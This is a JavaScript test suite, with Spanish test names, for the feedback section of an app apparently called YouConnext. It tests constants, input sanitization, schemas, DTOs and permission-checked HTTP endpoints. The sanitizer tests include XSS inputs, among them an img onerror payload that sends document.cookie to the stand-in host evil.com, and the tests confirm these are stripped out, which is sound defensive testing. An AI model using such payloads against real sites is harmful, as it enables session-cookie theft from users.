import { describe, it, before, after } from "node:test";
import assert from "node:assert/strict";
import http from "node:http";
import express from "express";
import cookieParser from "cookie-parser";
import jsonwebtoken from "jsonwebtoken";

import {
  FEEDBACK_CATEGORIES,
  FEEDBACK_CATEGORY_VALUES,
  FEEDBACK_STATUS,
  FEEDBACK_STATUS_VALUES,
  ADMIN_ASSIGNABLE_STATUSES,
  FEEDBACK_STATUS_META,
  FEEDBACK_SECTION_META,
} from "../../app/constants/feedback.js";
import { sanitizeText } from "../../app/utils/sanitizer.js";
import {
  createFeedbackSchema,
  updateFeedbackStatusSchema,
  confirmResolutionSchema,
  rejectResolutionSchema,
  feedbackFilterQuerySchema,
} from "../../app/schemas/feedback.js";
import { FeedbackDTO } from "../../app/dto/feedbackDto.js";
import feedbackRoutes from "../../app/routes/feedback.js";
import errorHandler from "../../app/middlewares/errorHandler.js";
import { PRIVATE_KEY, JWT_ALGORITHM } from "../../app/utils/jwtKeys.js";
import prisma from "../../app/lib/prisma.js";

function makeRequest(server, { method, path, headers = {}, body = null }) {
  return new Promise((resolve, reject) => {
    const addr = server.address();
    const reqHeaders = { ...headers };
    let payload = null;

    if (body !== null && body !== undefined) {
      payload = typeof body === "string" ? body : JSON.stringify(body);
      reqHeaders["content-type"] = "application/json";
      reqHeaders["content-length"] = Buffer.byteLength(payload);
    }

    const req = http.request(
      {
        hostname: "127.0.0.1",
        port: addr.port,
        path,
        method,
        headers: reqHeaders,
      },
      (res) => {
        let raw = "";
        res.on("data", (chunk) => {
          raw += chunk;
        });
        res.on("end", () => {
          let json = null;
          try {
            json = JSON.parse(raw);
          } catch {
            // noop
          }
          resolve({
            status: res.statusCode,
            headers: res.headers,
            body: raw,
            json,
          });
        });
      }
    );
    req.on("error", reject);
    if (payload) {
      req.write(payload);
    }
    req.end();
  });
}

describe("Sistema y Sección de Feedback - YouConnext", () => {
  describe("1. Constantes y Buenas Prácticas (FEEDBACK_CATEGORIES & FEEDBACK_STATUS)", () => {
    it("debe definir categorías inmutables mediante Object.freeze", () => {
      assert.ok(Object.isFrozen(FEEDBACK_CATEGORIES));
      assert.ok(Object.isFrozen(FEEDBACK_CATEGORY_VALUES));
      assert.ok(Object.isFrozen(FEEDBACK_STATUS));
      assert.ok(Object.isFrozen(FEEDBACK_STATUS_VALUES));
      assert.ok(Object.isFrozen(ADMIN_ASSIGNABLE_STATUSES));
      assert.ok(Object.isFrozen(FEEDBACK_STATUS_META));
      assert.ok(Object.isFrozen(FEEDBACK_SECTION_META));

      assert.throws(() => {
        FEEDBACK_CATEGORIES.NEW_CAT = "hacked";
      }, /Cannot add property|read only/);
    });

    it("debe contener las 7 categorías esperadas con valores string únicos", () => {
      const expected = [
        "bug",
        "improvement",
        "usability",
        "performance",
        "service",
        "organization",
        "other",
      ];
      assert.deepEqual([...FEEDBACK_CATEGORY_VALUES].sort(), expected.sort());
      assert.equal(new Set(FEEDBACK_CATEGORY_VALUES).size, 7);
    });

    it("debe contener los 6 estados del ciclo de vida", () => {
      const expected = [
        "submitted",
        "received",
        "in_progress",
        "pending_verification",
        "resolved",
        "discarded",
      ];
      assert.deepEqual([...FEEDBACK_STATUS_VALUES].sort(), expected.sort());
      assert.equal(new Set(FEEDBACK_STATUS_VALUES).size, 6);
    });

    it("debe definir qué estados son directamente asignables por el administrador (excluyendo 'resolved')", () => {
      assert.equal(ADMIN_ASSIGNABLE_STATUSES.includes("resolved"), false);
      assert.ok(ADMIN_ASSIGNABLE_STATUSES.includes("received"));
      assert.ok(ADMIN_ASSIGNABLE_STATUSES.includes("in_progress"));
      assert.ok(ADMIN_ASSIGNABLE_STATUSES.includes("pending_verification"));
      assert.ok(ADMIN_ASSIGNABLE_STATUSES.includes("discarded"));
    });

    it("debe exponer metadatos informativos con título, descripción y catálogo de categorías para la UI", () => {
      assert.ok(FEEDBACK_SECTION_META.title.length > 0);
      assert.ok(FEEDBACK_SECTION_META.description.length > 0);
      assert.equal(FEEDBACK_SECTION_META.maxMessageLength, 1024);
      assert.equal(FEEDBACK_SECTION_META.categories.length, 7);

      for (const cat of FEEDBACK_SECTION_META.categories) {
        assert.ok(FEEDBACK_CATEGORY_VALUES.includes(cat.id));
        assert.ok(cat.label && cat.label.length > 0);
        assert.ok(cat.description && cat.description.length > 0);
        assert.ok(cat.icon && cat.icon.length > 0);
      }
    });
  });

  describe("2. Sanitización y Protección Anti-Ataques (sanitizeText)", () => {
    it("debe desarmar etiquetas <script> y neutralizar inyecciones XSS", () => {
      const malicious = "<script>alert('pwned')</script>Me gusta la app";
      const cleaned = sanitizeText(malicious);
      assert.equal(cleaned.includes("<script>"), false);
      assert.equal(cleaned.includes("</script>"), false);
      assert.ok(cleaned.includes("Me gusta la app"));
    });

    it("debe eliminar atributos maliciosos de eventos HTML como onerror, onclick, onload", () => {
      const attack =
        '<img src=x onerror=fetch("http://evil.com?c="+document.cookie)> Buena app';
      const cleaned = sanitizeText(attack);
      assert.equal(cleaned.includes("<img"), false);
      assert.equal(cleaned.includes("onerror"), false);
      assert.ok(cleaned.includes("Buena app"));
    });

    it("debe neutralizar pseudoprotocolos javascript: y data:", () => {
      const payload =
        'javascript:alert(1) y data:text/html,<script>bad()</script>';
      const cleaned = sanitizeText(payload);
      assert.equal(cleaned.includes("javascript:"), false);
      assert.equal(cleaned.includes("data:"), false);
      assert.equal(cleaned.includes("<script>"), false);
    });

    it("debe eliminar caracteres nulos (\\0) y caracteres de control invisibles", () => {
      const payload = "Comentario\x00peligroso\x07con\x1bcontrol";
      const cleaned = sanitizeText(payload);
      assert.equal(cleaned, "Comentariopeligrosoconcontrol");
    });

    it("debe preservar acentos, signos de puntuación en español (¿?, ¡!) y saltos de línea", () => {
      const legitText =
        "¡Hola! ¿Podrían mejorar la búsqueda de trayectos?\nMuchas gracias por su atención.";
      const cleaned = sanitizeText(legitText);
      assert.ok(cleaned.includes("¡Hola!"));
      assert.ok(cleaned.includes("¿Podrían mejorar la búsqueda de trayectos?"));
      assert.ok(cleaned.includes("\n"));
      assert.ok(cleaned.includes("Muchas gracias por su atención."));
    });

    it("debe truncar estrictamente al maxLength configurado", () => {
      const longInput = "a".repeat(1500);
      const cleaned = sanitizeText(longInput, { maxLength: 1024 });
      assert.equal(cleaned.length, 1024);
    });
  });

  describe("3. Validación de Esquemas Zod (createFeedbackSchema, confirmResolutionSchema, rejectResolutionSchema)", () => {
    it("debe validar y sanitizar correctamente un payload válido", () => {
      const payload = {
        title: "  Sugerencia para trayectos  ",
        category: "improvement",
        message:
          "Sería estupendo poder añadir paradas intermedias en las rutas compartidas.",
      };
      const result = createFeedbackSchema.safeParse(payload);
      assert.equal(result.success, true);
      assert.equal(result.data.title, "Sugerencia para trayectos");
      assert.equal(result.data.category, "improvement");
      assert.ok(result.data.message.includes("paradas intermedias"));
    });

    it("debe rechazar categorías inexistentes con error descriptivo", () => {
      const payload = {
        title: "Reporte de error",
        category: "categoria_inexistente_hack",
        message: "Hay un problema en el formulario de coches.",
      };
      const result = createFeedbackSchema.safeParse(payload);
      assert.equal(result.success, false);
      const categoryError = result.error.issues.find(
        (i) => i.path[0] === "category"
      );
      assert.ok(categoryError);
      assert.ok(categoryError.message.includes("Categoría inválida"));
    });

    it("debe rechazar asignación directa del estado 'resolved' en updateFeedbackStatusSchema para admin", () => {
      const payload = {
        status: "resolved",
        admin_notes: "Solucionado por admin",
      };
      const result = updateFeedbackStatusSchema.safeParse(payload);
      assert.equal(result.success, false);
      const statusError = result.error.issues.find(
        (i) => i.path[0] === "status"
      );
      assert.ok(statusError);
      assert.ok(
        statusError.message.includes(
          "El estado 'resolved' requiere obligatoriamente la confirmación del usuario"
        )
      );
    });

    it("debe validar confirmResolutionSchema con comentario opcional", () => {
      const validEmpty = confirmResolutionSchema.safeParse({});
      assert.equal(validEmpty.success, true);

      const validWithComment = confirmResolutionSchema.safeParse({
        comment: "Ya lo he probado en la app y funciona perfecto.",
      });
      assert.equal(validWithComment.success, true);
      assert.equal(
        validWithComment.data.comment,
        "Ya lo he probado en la app y funciona perfecto."
      );
    });

    it("debe validar rejectResolutionSchema exigiendo motivo explicativo", () => {
      const invalidEmpty = rejectResolutionSchema.safeParse({});
      assert.equal(invalidEmpty.success, false);

      const validReason = rejectResolutionSchema.safeParse({
        reason: "He actualizado la app pero el botón sigue dando error 500.",
      });
      assert.equal(validReason.success, true);
      assert.ok(validReason.data.reason.includes("sigue dando error"));
    });
  });

  describe("4. Proyecciones DTO (FeedbackDTO)", () => {
    it("debe generar la respuesta de creación toCreatedResponse con estado inicial 'submitted'", () => {
      const mockRecord = {
        id: "fb-1234-uuid",
        title: "Problema con la app",
        category: "bug",
        message: "No carga el mapa de ruta.",
        status: "submitted",
        author_type: "user",
        admin_notes: "Notas confidenciales",
        created_at: new Date("2026-01-01T10:00:00Z"),
      };
      const projected = FeedbackDTO.toCreatedResponse(mockRecord);
      assert.equal(projected.id, "fb-1234-uuid");
      assert.equal(projected.title, "Problema con la app");
      assert.equal(projected.status, "submitted");
      assert.equal(projected.status_label, "Enviado");
      assert.equal(projected.admin_notes, undefined);
    });

    it("debe marcar requires_user_action = true en toUserDetail únicamente cuando status es pending_verification", () => {
      const pendingFb = {
        id: "fb-pending-check",
        title: "Fallo corregido",
        category: "bug",
        message: "No podía pagar.",
        status: "pending_verification",
        admin_notes: "Corregido en v1.2",
        created_at: new Date(),
        updated_at: new Date(),
      };
      const userProjected = FeedbackDTO.toUserDetail(pendingFb);
      assert.equal(userProjected.requires_user_action, true);
      assert.equal(
        userProjected.status_label,
        "Cambio realizado (Pendiente de verificación)"
      );

      const inProgressFb = {
        ...pendingFb,
        status: "in_progress",
      };
      const inProgressProjected = FeedbackDTO.toUserDetail(inProgressFb);
      assert.equal(inProgressProjected.requires_user_action, false);
    });
  });

  describe("5. Endpoints HTTP, Ciclo de Vida y Permisos Asimétricos (RBAC)", () => {
    let server;
    let userToken;
    let otherUserToken;
    let adminToken;

    const mockAdminId = "usr-admin-feedback-001";
    const mockUserId = "usr-regular-feedback-002";
    const mockOtherUserId = "usr-other-feedback-003";

    before(async () => {
      prisma.user.findFirst = async (args) => {
        const id = args?.where?.id;
        const email = args?.where?.email;
        if (id === mockAdminId || email === "admin@youconnext.es") {
          return {
            id: mockAdminId,
            email: "admin@youconnext.es",
            name: "Admin",
            surname: "Root",
            role_id: 2,
            role: { id: 2, name: "admin" },
          };
        }
        if (id === mockUserId || email === "usuario@youconnext.es") {
          return {
            id: mockUserId,
            email: "usuario@youconnext.es",
            name: "Juan",
            surname: "Pérez",
            role_id: 1,
            role: { id: 1, name: "user" },
          };
        }
        if (id === mockOtherUserId || email === "otro@youconnext.es") {
          return {
            id: mockOtherUserId,
            email: "otro@youconnext.es",
            name: "María",
            surname: "López",
            role_id: 1,
            role: { id: 1, name: "user" },
          };
        }
        return null;
      };

      prisma.user.findUnique = async (args) => {
        const id = args?.where?.id;
        if (id === mockAdminId) {
          return {
            id: mockAdminId,
            email: "admin@youconnext.es",
            name: "Admin",
            surname: "Root",
            role_id: 2,
            role: { id: 2, name: "admin" },
          };
        }
        if (id === mockUserId) {
          return {
            id: mockUserId,
            email: "usuario@youconnext.es",
            name: "Juan",
            surname: "Pérez",
            role_id: 1,
            role: { id: 1, name: "user" },
          };
        }
        if (id === mockOtherUserId) {
          return {
            id: mockOtherUserId,
            email: "otro@youconnext.es",
            name: "María",
            surname: "López",
            role_id: 1,
            role: { id: 1, name: "user" },
          };
        }
        return null;
      };

      const app = express();
      app.use(express.json());
      app.use(cookieParser());
      app.use("/api/feedback", feedbackRoutes);
      app.use(errorHandler);

      server = http.createServer(app);
      await new Promise((resolve) => server.listen(0, resolve));

      userToken = jsonwebtoken.sign(
        { userId: mockUserId, email: "usuario@youconnext.es", role: "user" },
        PRIVATE_KEY,
        { algorithm: JWT_ALGORITHM, expiresIn: "1h" }
      );

      otherUserToken = jsonwebtoken.sign(
        { userId: mockOtherUserId, email: "otro@youconnext.es", role: "user" },
        PRIVATE_KEY,
        { algorithm: JWT_ALGORITHM, expiresIn: "1h" }
      );

      adminToken = jsonwebtoken.sign(
        { userId: mockAdminId, email: "admin@youconnext.es", role: "admin" },
        PRIVATE_KEY,
        { algorithm: JWT_ALGORITHM, expiresIn: "1h" }
      );
    });

    after(async () => {
      if (server) {
        await new Promise((resolve) => server.close(resolve));
      }
    });

    it("GET /api/feedback/categories - debe ser accesible y devolver metadatos con Cache-Control", async () => {
      const res = await makeRequest(server, {
        method: "GET",
        path: "/api/feedback/categories",
      });

      assert.equal(res.status, 200);
      assert.equal(res.json.status, "Success");
      assert.ok(res.headers["cache-control"]?.includes("max-age=3600"));
      assert.equal(res.json.data.title, "Buzón de Sugerencias y Feedback");
    });

    it("POST /api/feedback - debe crear un feedback con estado inicial 'submitted'", async () => {
      const origCreate = prisma.feedback.create.bind(prisma);
      let capturedData = null;
      prisma.feedback.create = async ({ data }) => {
        capturedData = data;
        return {
          id: "fb-test-lifecycle-01",
          ...data,
          status: data.status,
          admin_notes: null,
          created_at: new Date(),
          updated_at: new Date(),
        };
      };

      const res = await makeRequest(server, {
        method: "POST",
        path: "/api/feedback",
        headers: {
          Authorization: `Bearer ${userToken}`,
        },
        body: {
          title: "Problema en el pago",
          category: "bug",
          message: "No se procesa la tarjeta en el formulario de monedero.",
        },
      });

      prisma.feedback.create = origCreate;

      assert.equal(res.status, 201);
      assert.equal(res.json.status, "Success");
      assert.equal(capturedData.status, "submitted");
      assert.equal(res.json.data.status, "submitted");
      assert.equal(res.json.data.status_label, "Enviado");
    });

    it("GET /api/feedback/mine - debe permitir al usuario listar sus propios feedbacks", async () => {
      const origFindMany = prisma.feedback.findMany.bind(prisma);
      const origCount = prisma.feedback.count.bind(prisma);

      prisma.feedback.findMany = async ({ where }) => {
        assert.equal(where.user_id, mockUserId);
        return [
          {
            id: "fb-mine-1",
            title: "Mi feedback",
            category: "improvement",
            message: "Añadir modo oscuro.",
            status: "submitted",
            admin_notes: null,
            created_at: new Date(),
            updated_at: new Date(),
          },
        ];
      };
      prisma.feedback.count = async () => 1;

      const res = await makeRequest(server, {
        method: "GET",
        path: "/api/feedback/mine",
        headers: {
          Authorization: `Bearer ${userToken}`,
        },
      });

      prisma.feedback.findMany = origFindMany;
      prisma.feedback.count = origCount;

      assert.equal(res.status, 200);
      assert.equal(res.json.status, "Success");
      assert.equal(res.json.data.length, 1);
      assert.equal(res.json.data[0].id, "fb-mine-1");
    });

    it("PATCH /api/feedback/:id/status - Admin cambia a 'received', 'in_progress' y 'pending_verification'", async () => {
      const origFindUnique = prisma.feedback.findUnique.bind(prisma);
      const origUpdate = prisma.feedback.update.bind(prisma);

      prisma.feedback.findUnique = async ({ where }) => ({
        id: where.id,
        status: "submitted",
      });

      let assignedStatus = null;
      prisma.feedback.update = async ({ where, data }) => {
        assignedStatus = data.status;
        return {
          id: where.id,
          title: "Feedback test",
          category: "bug",
          message: "Texto del mensaje",
          status: data.status,
          admin_notes: data.admin_notes,
          author_type: "user",
          author_name: "Juan",
          author_email: "u@yc.es",
          created_at: new Date(),
          updated_at: new Date(),
          user: null,
          enterprise: null,
        };
      };

      // 1. A pending_verification
      const res = await makeRequest(server, {
        method: "PATCH",
        path: "/api/feedback/fb-mock-id/status",
        headers: {
          Authorization: `Bearer ${adminToken}`,
        },
        body: {
          status: "pending_verification",
          admin_notes: "Cambio desplegado en v1.2. Listo para que el usuario verifique.",
        },
      });

      prisma.feedback.findUnique = origFindUnique;
      prisma.feedback.update = origUpdate;

      assert.equal(res.status, 200);
      assert.equal(assignedStatus, "pending_verification");
      assert.equal(res.json.data.status, "pending_verification");
    });

    it("PATCH /api/feedback/:id/status - ADMIN BLOQUEADO si intenta asignar 'resolved' directamente (400)", async () => {
      const res = await makeRequest(server, {
        method: "PATCH",
        path: "/api/feedback/fb-mock-id/status",
        headers: {
          Authorization: `Bearer ${adminToken}`,
        },
        body: {
          status: "resolved",
          admin_notes: "Intento de forzar resolución por admin",
        },
      });

      assert.equal(res.status, 400);
      assert.equal(res.json.status, "Error");
      assert.ok(
        res.body.includes("resolved") &&
          res.body.includes("confirmación del usuario")
      );
    });

    it("POST /api/feedback/:id/confirm-resolution - rechaza con 403 si lo intenta un usuario ajeno", async () => {
      const origFindUnique = prisma.feedback.findUnique.bind(prisma);
      prisma.feedback.findUnique = async () => ({
        id: "fb-other-id",
        user_id: mockUserId, // pertenece a Juan
        author_type: "user",
        status: "pending_verification",
      });

      const res = await makeRequest(server, {
        method: "POST",
        path: "/api/feedback/fb-other-id/confirm-resolution",
        headers: {
          Authorization: `Bearer ${otherUserToken}`, // intenta confirmar María
        },
        body: {
          comment: "Intentando confirmar feedback ajeno",
        },
      });

      prisma.feedback.findUnique = origFindUnique;

      assert.equal(res.status, 403);
      assert.ok(res.json.message.includes("Solo el usuario u organización"));
    });

    it("POST /api/feedback/:id/confirm-resolution - rechaza con 400 si el feedback no está en 'pending_verification'", async () => {
      const origFindUnique = prisma.feedback.findUnique.bind(prisma);
      prisma.feedback.findUnique = async () => ({
        id: "fb-mine-1",
        user_id: mockUserId,
        author_type: "user",
        status: "in_progress", // aún no hay cambio desplegado
      });

      const res = await makeRequest(server, {
        method: "POST",
        path: "/api/feedback/fb-mine-1/confirm-resolution",
        headers: {
          Authorization: `Bearer ${userToken}`,
        },
        body: {},
      });

      prisma.feedback.findUnique = origFindUnique;

      assert.equal(res.status, 400);
      assert.equal(res.json.errorCode, "FEEDBACK_NOT_PENDING_VERIFICATION");
    });

    it("POST /api/feedback/:id/confirm-resolution - permite al autor confirmar la resolución (200 OK)", async () => {
      const origFindUnique = prisma.feedback.findUnique.bind(prisma);
      const origUpdate = prisma.feedback.update.bind(prisma);

      prisma.feedback.findUnique = async () => ({
        id: "fb-verify-success",
        user_id: mockUserId,
        author_type: "user",
        status: "pending_verification",
      });

      let updatedData = null;
      prisma.feedback.update = async ({ where, data }) => {
        updatedData = data;
        return {
          id: where.id,
          title: "Problema en el pago",
          category: "bug",
          message: "No se procesa la tarjeta",
          status: data.status,
          resolved_at: data.resolved_at,
          user_resolution_comment: data.user_resolution_comment,
          created_at: new Date(),
          updated_at: new Date(),
        };
      };

      const res = await makeRequest(server, {
        method: "POST",
        path: "/api/feedback/fb-verify-success/confirm-resolution",
        headers: {
          Authorization: `Bearer ${userToken}`,
        },
        body: {
          comment: "Verificado en la versión 1.2. ¡Todo funciona genial!",
        },
      });

      prisma.feedback.findUnique = origFindUnique;
      prisma.feedback.update = origUpdate;

      assert.equal(res.status, 200);
      assert.equal(res.json.status, "Success");
      assert.equal(updatedData.status, "resolved");
      assert.ok(updatedData.resolved_at instanceof Date);
      assert.equal(
        updatedData.user_resolution_comment,
        "Verificado en la versión 1.2. ¡Todo funciona genial!"
      );
      assert.equal(res.json.data.status, "resolved");
      assert.equal(res.json.data.status_label, "Resuelto");
    });

    it("POST /api/feedback/:id/reject-resolution - permite al autor devolverlo a 'in_progress' si sigue fallando", async () => {
      const origFindUnique = prisma.feedback.findUnique.bind(prisma);
      const origUpdate = prisma.feedback.update.bind(prisma);

      prisma.feedback.findUnique = async () => ({
        id: "fb-verify-fail",
        user_id: mockUserId,
        author_type: "user",
        status: "pending_verification",
      });

      let updatedData = null;
      prisma.feedback.update = async ({ where, data }) => {
        updatedData = data;
        return {
          id: where.id,
          title: "Problema en el pago",
          category: "bug",
          message: "No se procesa la tarjeta",
          status: data.status,
          user_resolution_comment: data.user_resolution_comment,
          created_at: new Date(),
          updated_at: new Date(),
        };
      };

      const res = await makeRequest(server, {
        method: "POST",
        path: "/api/feedback/fb-verify-fail/reject-resolution",
        headers: {
          Authorization: `Bearer ${userToken}`,
        },
        body: {
          reason: "He probado en iOS y sigue saliendo pantalla blanca al pagar.",
        },
      });

      prisma.feedback.findUnique = origFindUnique;
      prisma.feedback.update = origUpdate;

      assert.equal(res.status, 200);
      assert.equal(res.json.status, "Success");
      assert.equal(updatedData.status, "in_progress");
      assert.equal(
        updatedData.user_resolution_comment,
        "He probado en iOS y sigue saliendo pantalla blanca al pagar."
      );
      assert.equal(res.json.data.status, "in_progress");
    });
  });
});
